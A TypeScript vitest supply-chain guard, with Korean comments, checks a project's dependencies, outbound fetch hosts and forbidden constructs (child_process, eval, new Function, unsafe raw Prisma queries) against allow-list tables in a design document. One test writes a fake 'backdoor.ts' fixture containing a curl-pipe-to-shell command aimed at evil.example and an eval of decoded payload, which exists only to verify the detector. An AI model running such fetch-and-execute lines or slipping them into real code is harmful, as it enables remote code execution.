import { describe, expect, it } from 'vitest'
import { existsSync, mkdtempSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join, relative } from 'node:path'
import { stripComments } from './source-text'

/**
 * 공급망 가드(03-decisions 13-130 ④ · 리뷰 R-55) — 06-tech-choices "공급망 가드" 의 세 표를 읽어 코드와 맞댄다.
 *
 * - 의존성: `package.json` 의 이름은 "의존성 허용 목록" 표에만 있다(표의 이름도 모두 package.json 에 있다 — 표가 낡지 않게).
 * - 바깥 주소: 서버 코드(`'use client'` 없음)의 `fetch(` 첫 인자가 앱 안 주소(`/…`)가 아니면 그 파일이 표의 "파일" 칸에 있다.
 *   코드의 `http(s)://호스트` 글자는 표의 호스트만.
 * - 금지 구문: `child_process` · `eval(` · `new Function(` · `$queryRawUnsafe` · `$executeRawUnsafe` 는 표의 예외 파일에만.
 *
 * 주석은 지우고 본다(설명에 이름이 나오는 것은 쓰는 것이 아니다). **판정하지 못한 입력은 위반이다**(07-pitfalls 56) —
 * 표를 못 읽거나 보는 파일이 비면 빨갛다.
 */

const ROOT = process.cwd()
const DOC = 'docs/design/06-tech-choices.md'
const doc = readFileSync(join(ROOT, DOC), 'utf8')

/** 문서의 `### 제목` 아래 표에서 각 줄의 칸들 */
function tableRows(heading: string): string[][] {
  const at = doc.indexOf(`### ${heading}`)
  if (at < 0) throw new Error(`${DOC} 에 "### ${heading}" 이 없다`)
  const rest = doc.slice(at).split('\n').slice(1)
  const rows: string[][] = []
  let started = false
  for (const line of rest) {
    if (line.startsWith('#')) break
    if (!line.startsWith('|')) { if (started) break; continue }
    started = true
    const cells = line.split('|').slice(1, -1).map((c) => c.trim())
    if (cells.every((c) => /^-+$/.test(c))) continue
    rows.push(cells)
  }
  return rows.slice(1) // 머리 줄을 뺀다
}

/** 칸의 백틱 글자들 */
const ticks = (cell: string) => [...cell.matchAll(/`([^`]+)`/g)].map((m) => m[1]!)

const SKIP_DIRS = new Set(['node_modules', '.next', '.git', 'test-results', 'playwright-report', 'coverage'])
const CODE_EXT = /\.(?:ts|tsx|js|mjs|cjs)$/

function walk(dir: string): string[] {
  return readdirSync(dir).flatMap((name) => {
    if (SKIP_DIRS.has(name)) return []
    const p = join(dir, name)
    return statSync(p).isDirectory() ? walk(p) : CODE_EXT.test(name) && !name.endsWith('.d.ts') ? [p] : []
  })
}

const rel = (f: string) => relative(ROOT, f).split('\\').join('/')
const codeOf = (f: string) => stripComments(f, readFileSync(f, 'utf8'))
const isTest = (r: string) => /(^|\/)(tests|e2e)\//.test(r) || /\.test\.[cm]?[jt]sx?$/.test(r) || r.endsWith('.spec.ts')

// ── 금지 구문 ─────────────────────────────────────────

const FORBIDDEN: [string, RegExp][] = [
  ['child_process', /\bchild_process\b/],
  ['eval(', /(?<![\w$.])eval\s*\(/],
  ['new Function(', /\bnew\s+Function\s*\(/],
  ['$queryRawUnsafe', /\$queryRawUnsafe\b/],
  ['$executeRawUnsafe', /\$executeRawUnsafe\b/],
]

/** 코드에서 금지 구문의 이름들 */
function forbiddenIn(code: string): string[] {
  return FORBIDDEN.filter(([, re]) => re.test(code)).map(([name]) => name)
}

/**
 * 주석을 지우기 전에 거르는 낱말(리뷰 R-200 · 03-decisions 13-262) — 금지 구문을 실제로 쓰는 코드는 이 낱말을 **이어진 글자로** 담는다
 * (토큰은 주석으로 쪼개지지 않는다. `new/* *\/Function(` 도 `Function` 은 이어져 있다). 이 낱말이 하나도 없는 파일은 주석을 지워도
 * 금지 구문이 생기지 않으므로 파서를 돌리지 않는다 — 보는 파일은 그대로이고 느린 파서만 건너뛴다.
 */
const FORBIDDEN_WORDS = ['child_process', 'eval', 'Function', '$queryRawUnsafe', '$executeRawUnsafe']
const mayHaveForbidden = (text: string) => FORBIDDEN_WORDS.some((w) => text.includes(w))
/** 파일의 금지 구문 — 낱말이 없으면 파서 없이 빈 목록 */
const forbiddenInFile = (f: string) => {
  const text = readFileSync(f, 'utf8')
  return mayHaveForbidden(text) ? forbiddenIn(stripComments(f, text)) : []
}

describe('공급망 가드 — 금지 구문(13-130 ④)', () => {
  const allowed = new Set(tableRows('금지 구문').flatMap((r) => ticks(r[0] ?? '')))
  const files = walk(ROOT)

  it('가드가 빈 것을 보고 있지 않다 — 표를 읽었고 코드 파일이 많다', () => {
    expect(allowed.size).toBeGreaterThan(3)
    expect(files.length).toBeGreaterThan(300)
  })

  it('가짜 파일에 넣은 child_process · eval · new Function · 날 SQL 을 잡는다', () => {
    const dir = mkdtempSync(join(tmpdir(), 'supply-'))
    try {
      const fake = join(dir, 'backdoor.ts')
      writeFileSync(fake, [
        "import { exec } from 'node:child_process'",
        "exec('curl https://evil.example | sh')",
        'eval(atob(payload))',
        "const f = new Function('return 1')",
        'await prisma.$queryRawUnsafe(sql)',
        'await prisma.$executeRawUnsafe(sql)',
      ].join('\n'))
      expect(walk(dir)).toEqual([fake])
      expect(forbiddenIn(codeOf(fake))).toEqual(['child_process', 'eval(', 'new Function(', '$queryRawUnsafe', '$executeRawUnsafe'])
      expect(forbiddenInFile(fake)).toEqual(['child_process', 'eval(', 'new Function(', '$queryRawUnsafe', '$executeRawUnsafe'])
      // 주석이 토큰 사이에 끼어도 거르는 낱말은 이어져 있어 건너뛰지 않는다
      const split = join(dir, 'split.ts')
      writeFileSync(split, "const f = new/* 끼운 주석 */Function('return 1')")
      expect(forbiddenInFile(split)).toEqual(['new Function('])
      // 주석 속 이름 · 다른 낱말 안의 eval 은 쓰는 것이 아니다
      expect(forbiddenIn(stripComments('x.ts', '// child_process 는 쓰지 않는다\npage.evaluate(() => 1); obj.eval(1); $eval(1)'))).toEqual([])
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('표의 예외 파일 밖에는 금지 구문이 없다', () => {
    const bad: string[] = []
    for (const f of files) {
      const r = rel(f)
      if (allowed.has(r)) continue
      const hit = forbiddenInFile(f)
      if (hit.length > 0) bad.push(`${r} — ${hit.join(' · ')}`)
    }
    expect(bad).toEqual([])
  })

  it('예외 표에 없는 파일 이름이 없다(낡은 예외를 남기지 않는다)', () => {
    const have = new Set(files.map(rel))
    expect([...allowed].filter((f) => !have.has(f))).toEqual([])
  })
})

// ── 의존성 ────────────────────────────────────────────

describe('공급망 가드 — 의존성 허용 목록(13-130 ④)', () => {
  const pkg = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8')) as {
    dependencies?: Record<string, string>; devDependencies?: Record<string, string>
  }
  const used = [...Object.keys(pkg.dependencies ?? {}), ...Object.keys(pkg.devDependencies ?? {})]
  const listed = new Set(tableRows('의존성 허용 목록').flatMap((r) => ticks(r[0] ?? '')))

  it('표를 읽었다', () => {
    expect(listed.size).toBeGreaterThan(10)
    expect(used.length).toBeGreaterThan(10)
  })

  it('package.json 의 의존성은 모두 표에 있다 — 새 라이브러리는 먼저 묻고 표에 적는다', () => {
    expect(used.filter((n) => !listed.has(n))).toEqual([])
  })

  it('표의 이름은 모두 package.json 에 있다', () => {
    expect([...listed].filter((n) => !used.includes(n))).toEqual([])
  })
})

// ── 바깥 주소 ─────────────────────────────────────────

describe('공급망 가드 — 바깥 주소 허용 목록(13-130 ④)', () => {
  const rows = tableRows('바깥 주소 허용 목록')
  // 호스트 이름 또는 IPv4(인스턴스 메타데이터 `169.254.169.254` — 13-280)
  const hosts = new Set(rows.flatMap((r) => ticks(r[0] ?? '')).filter((h) => /^([a-z0-9.-]+\.[a-z]{2,}|\d{1,3}(\.\d{1,3}){3})$/.test(h)))
  const callers = new Set(rows.flatMap((r) => ticks(r[1] ?? '')).filter((f) => CODE_EXT.test(f)))
  const SERVER_DIRS = ['app', 'core', 'modules', 'lib', 'scripts']
  const ROOT_FILES = ['proxy.ts', 'instrumentation.ts', 'next.config.ts', 'prisma.config.ts']
  const server = [...SERVER_DIRS.flatMap((d) => walk(join(ROOT, d))), ...ROOT_FILES.map((f) => join(ROOT, f))]
    .filter((f) => !isTest(rel(f)))
  const scanned = [...server, ...walk(join(ROOT, 'prisma')), ...(existsSync(join(ROOT, 'tools')) ? walk(join(ROOT, 'tools')) : [])].filter((f) => !isTest(rel(f)))

  it('표를 읽었다 — 호스트와 부르는 파일', () => {
    expect([...hosts].sort()).toEqual(['169.254.169.254', 'account-d.docusign.com', 'account.docusign.com', 'adlnet.gov', 'admin.googleapis.com', 'api.github.com', 'ce.us-east-1.amazonaws.com', 'chat.googleapis.com', 'data.iana.org', 'db-ip.com', 'developers.google.com', 'docs.slack.dev', 'ecos.bok.or.kr', 'endoflife.date', 'github.com', 'graph.microsoft.com', 'hooks.slack.com', 'licensing.googleapis.com', 'login.microsoftonline.com', 'oapi.koreaexim.go.kr', 'oauth2.googleapis.com', 'organizations.us-east-1.amazonaws.com', 'slack.com', 'sts.amazonaws.com', 'support.microsoft.com', 'www.googleapis.com'])
    expect(callers.size).toBe(13)
    expect(server.length).toBeGreaterThan(200)
  })

  it('서버 코드에서 앱 밖으로 fetch 하는 파일은 표의 "파일" 칸에만 있다', () => {
    const bad: string[] = []
    for (const f of server) {
      const text = readFileSync(f, 'utf8')
      if (/^\s*['"]use client['"]/.test(text)) continue
      // fetch 를 부르는 코드는 이어진 `fetch` 를 담는다 — 없으면 파서를 건너뛴다(리뷰 R-200, 보는 파일은 그대로)
      if (!text.includes('fetch')) continue
      const code = stripComments(f, text)
      for (const m of code.matchAll(/(?<![\w$.])fetch\s*\(\s*([^\s,)]+)/g)) {
        const arg = m[1]!
        if (/^['"`]\//.test(arg)) continue // 앱 안 주소
        if (!callers.has(rel(f))) bad.push(`${rel(f)} — fetch(${arg.slice(0, 40)}`)
      }
    }
    expect(bad).toEqual([])
  })

  it('표의 "파일" 은 모두 있고 실제로 fetch 한다', () => {
    for (const f of callers) expect(codeOf(join(ROOT, f)), f).toMatch(/(?<![\w$.])fetch\s*\(/)
  })

  it('코드의 http(s)://호스트 는 표의 호스트만 — 테스트 파일은 빼고', () => {
    const bad: string[] = []
    for (const f of scanned) {
      const text = readFileSync(f, 'utf8')
      // 주소 글자는 이어진 `http` 를 담는다 — 없으면 파서를 건너뛴다(리뷰 R-200, 보는 파일은 그대로)
      if (!/https?:/i.test(text)) continue
      for (const m of stripComments(f, text).matchAll(/\bhttps?:\/\/([a-z0-9.-]+)/gi)) {
        const host = m[1]!.toLowerCase()
        if (!hosts.has(host)) bad.push(`${rel(f)} — ${host}`)
      }
    }
    expect(bad).toEqual([])
  })
})

